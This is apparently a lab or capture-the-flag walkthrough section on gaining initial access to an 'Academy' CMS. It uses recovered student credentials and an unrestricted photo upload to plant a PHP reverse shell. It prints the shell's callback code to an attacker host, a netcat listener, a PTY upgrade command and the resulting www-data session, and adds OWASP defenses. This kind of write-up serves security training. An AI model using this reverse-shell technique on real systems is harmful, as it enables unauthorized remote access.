# 06 — Initial Access: Authenticated RCE via File Upload

## Overview

With valid credentials recovered (`10201321` / `student`, see
[05 — Credentials](../05-Credentials/README.md)), this phase covers
authenticating to the Academy CMS student portal, locating a file upload
feature, and using it to upload a PHP reverse shell for remote code
execution.

## Objectives

- Authenticate to the web application using recovered credentials.
- Identify a feature that accepts file uploads.
- Upload a PHP reverse shell and trigger execution.
- Catch the resulting shell with a listener.

## Important Terminology

| Term | Definition |
|---|---|
| Unrestricted file upload | A vulnerability class where an application fails to validate uploaded file type or content, allowing executable code to be stored and later executed by the server |
| Reverse shell | A shell session initiated outward from the target back to an attacker-controlled listener, bypassing inbound firewall restrictions |
| `www-data` | The default low-privilege user Apache/PHP processes run as on Debian-based systems |

## Concepts Explained

Many student or course-registration applications include a profile photo
upload feature. If the server only checks the file extension, or performs
no validation at all, rather than verifying the actual file content type,
an attacker can upload a script disguised as an image and have the web
server execute it directly when the file is requested.

## Commands and Syntax

```bash
nc -lvnp 9000
```

## Command Breakdown

| Flag | Description |
|---|---|
| `-l` | Listen for an incoming connection |
| `-v` | Verbose output |
| `-n` | Skip DNS resolution |
| `-p 9000` | Listen on local port 9000 |

## Examples

**Step 1 — Authenticate to the student portal.** Using the recovered
credentials (Reg No `10201321`, password `student`) at
`http://192.168.237.142/academy/`, authentication succeeded and returned
the Student Registration profile page, confirming the student record
disclosed via the SQL `INSERT` in `note.txt` (see
[04 — FTP](../04-FTP/README.md)):

- Student Name: `Rum Ham`
- Student Reg No: `10201321`
- Pincode: `777777`
- CGPA: `7.60`
- An "Upload New Photo" file input, with an Update button.

**Step 2 — Prepare a PHP reverse shell.** A PHP reverse shell (based on
the well-known pentestmonkey-style `Shell` class) was configured to call
back to the attacker host and port, and staged for upload via the
profile photo field:

```php
// change the host address and/or port number as necessary
$sh = new Shell('192.168.237.130', 9000);
$sh->run();
unset($sh);
```

**Step 3 — Start a listener and upload the payload.**

```bash
nc -lvnp 9000
```

The prepared PHP file was submitted through the Upload New Photo field on
the Student Registration page and confirmed via the Update button. The
uploaded file was then requested in the browser, from its path under the
application's photo storage directory, to trigger execution.

**Step 4 — Catch the shell.**

**Result:**

```text
listening on [any] 9000 ...
connect to [192.168.237.130] from (UNKNOWN) [192.168.237.142] 34970
SOCKET: Shell has connected! PID: 857
python -c 'import pty; pty.spawn("/bin/bash")'
www-data@academy:/var/www/html/academy/studentphoto$
```

## Screenshots

![Student profile page after authenticating with recovered credentials](../../images/student-profile-page.png)

![PHP reverse shell payload configured with the attacker host and port](../../images/php-reverse-shell-code.png)

![Netcat listener catching the www-data reverse shell](../../images/netcat-www-data-shell.png)

## Observations

- The upload feature accepted a `.php` file without enforcing an
  image-only file type restriction, allowing direct script execution once
  the file was requested over HTTP.
- The uploaded file was stored under
  `/var/www/html/academy/studentphoto/`, confirming the web application's
  installation path on disk.
- The resulting shell runs as `www-data`, the default low-privilege
  Apache service account, not as a named system user.
- A PTY upgrade (`python -c 'import pty; pty.spawn("/bin/bash")'`) was
  used immediately after catching the shell to obtain a fully interactive
  session.

## Common Mistakes

- Uploading a payload without first confirming that the storage path is
  web-accessible and that the server will execute `.php` content in that
  directory.
- Starting the payload before the `nc` listener is running, resulting in
  a missed connection.
- Working in a raw, non-PTY shell, which lacks job control, tab
  completion, and command history. Upgrading to a PTY significantly
  improves usability for follow-on enumeration.

## Notes

The application web root confirmed here
(`/var/www/html/academy/`) matches the `academy` directory discovered
during content fuzzing in [03 — Web](../03-Web/README.md).

## Additional Context

> [!WARNING]
> Supplementary background, not derived from the lab notes.

Unrestricted file upload is consistently ranked among the OWASP Top 10
risk categories, falling under Broken Access Control or Security
Misconfiguration depending on the OWASP version. Defenses include
validating file content rather than extension, storing uploads outside
the web root, disabling script execution in upload directories, and
enforcing strict allow-lists for accepted file types.

## References

- [OWASP: Unrestricted File Upload](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- [PayloadsAllTheThings: Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)

## Key Takeaways

- Valid application credentials combined with an unvalidated file upload
  feature achieved remote code execution.
- Confirm the web-accessible storage path of an upload before attempting
  to trigger it.
- Upgrading a raw reverse shell to a PTY early makes all subsequent
  enumeration and privilege escalation work significantly easier.
